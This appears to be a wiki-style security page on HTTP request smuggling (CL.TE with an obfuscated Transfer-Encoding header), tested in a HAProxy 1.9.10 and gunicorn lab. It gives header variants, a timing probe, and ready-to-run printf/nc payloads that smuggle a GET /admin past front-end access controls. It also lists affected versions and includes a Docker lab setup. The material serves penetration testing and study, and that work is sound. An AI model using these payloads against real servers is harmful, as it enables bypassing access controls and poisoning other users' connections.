# HTTP Request Smuggling

{% hint style="info" %}
Everything on this page was reproduced in a lab with HAProxy 1.9.10 in front of gunicorn 20.0.4 (Flask app). Only the CL.TE variant is covered because it is the only one tested so far. The lab is at the end of the page so the commands can be replayed.
{% endhint %}

## CL.TE with an obfuscated Transfer-Encoding

The front end does not recognize the `Transfer-Encoding` header and uses `Content-Length`. The back end strips the extra character, reads the body as chunked, stops at the `0` chunk and treats the rest as the start of the next request.

### Header variants

Tested one by one against HAProxy 1.9.10 + gunicorn 20.0.4:

```bash
#Smuggled
Transfer-Encoding:\x0bchunked      #Vertical tab before the value
Transfer-Encoding:\x0cchunked      #Form feed before the value
Transfer-Encoding: chunked\x0b     #Vertical tab after the value

#Not smuggled
Transfer-Encoding: chunked         #Both sides agree on chunked
Transfer-Encoding:\tchunked        #Both sides agree on chunked
Transfer-Encoding : chunked        #Front end answers 400
Transfer-Encoding: xchunked        #Both sides agree on Content-Length
```

### Detection by timing

The front end forwards 4 bytes of body (`1\r\nZ`). A back end that reads chunked gets one chunk and waits for the next one, so the response hangs until the timeout.

```bash
time (printf 'POST / HTTP/1.1\r\nHost: target\r\nContent-Length: 4\r\nTransfer-Encoding:\x0bchunked\r\n\r\n1\r\nZ\r\nQ' | nc -w 8 target 80)

#Vulnerable: no response, the command ends at the nc timeout (8s in the lab)
#Not vulnerable: immediate response (200 or 400)
```

{% hint style="warning" %}
Use the timing probe first. The exploit below poisons a back-end connection, and on a live target the next request on that connection can belong to another user.
{% endhint %}

### Bypass front-end access controls

The front end blocks `/admin` (403). The smuggled request never passes through its rules.

```bash
#1. Attack. Content-Length is the size of everything after the blank line (here 37)
printf 'POST / HTTP/1.1\r\nHost: target\r\nContent-Length: 37\r\nTransfer-Encoding:\x0bchunked\r\n\r\n0\r\n\r\nGET /admin HTTP/1.1\r\nX-Ignore: x' | nc -w 2 target 80

#2. Follow-up on a new connection. Its response is the one for GET /admin
printf 'GET / HTTP/1.1\r\nHost: target\r\n\r\n' | nc -w 2 target 80
```

* The smuggled request ends with an unfinished header (`X-Ignore: x`, no line break). The request line of the follow-up request is appended to it and discarded, and its remaining headers complete the smuggled request.
* A wrong `Content-Length` breaks the attack: with 39 instead of 37 the front end waited for more body and returned an error.

### Requirements found while testing

* The back end must keep connections open. With gunicorn default `sync` workers the attack did **not** work (the connection is closed after each response and the leftover bytes are lost). It worked with `gthread` workers.
* The front end must reuse back-end connections between clients (`http-reuse always` in the lab).

### Affected versions

| Front end | Back end | Result |
| --- | --- | --- |
| HAProxy 1.9.10 | gunicorn 20.0.4 | Smuggled |
| HAProxy 1.9.10 | gunicorn 21.2.0 | Smuggled |
| HAProxy 1.9.10 | gunicorn 22.0.0 | Not smuggled (back end answers 500) |
| HAProxy 2.8.32 | gunicorn 20.0.4 | Not smuggled (front end answers 400) |

## Lab

```bash
#app.py
from flask import Flask, request
app = Flask(__name__)
@app.route('/', defaults={'p': ''}, methods=['GET','POST'])
@app.route('/<path:p>', methods=['GET','POST'])
def a(p):
    return f"BACKEND saw: {request.method} /{p} body={request.get_data()!r}\n"
```

```bash
#haproxy.cfg
defaults
    mode http
    timeout connect 5s
    timeout client 10s
    timeout server 10s
    http-reuse always
frontend fe
    bind *:80
    acl forbidden path_beg /admin
    http-request deny if forbidden
    default_backend be
backend be
    server s1 backend:8000
```

```bash
#Dockerfile (back end)
FROM python:3.8-slim
RUN pip install flask==2.0.3 werkzeug==2.0.3 gunicorn==20.0.4
COPY app.py /app/app.py
WORKDIR /app
CMD ["gunicorn","-b","0.0.0.0:8000","-w","1","-k","gthread","--threads","4","--keep-alive","60","app:app"]
```

```bash
docker build -t lab-gunicorn .
docker network create smug
docker run -d --name backend --network smug lab-gunicorn
docker run -d --name haproxy --network smug -p 127.0.0.1:18080:80 -v $PWD/haproxy.cfg:/usr/local/etc/haproxy/haproxy.cfg:ro haproxy:1.9.10
```
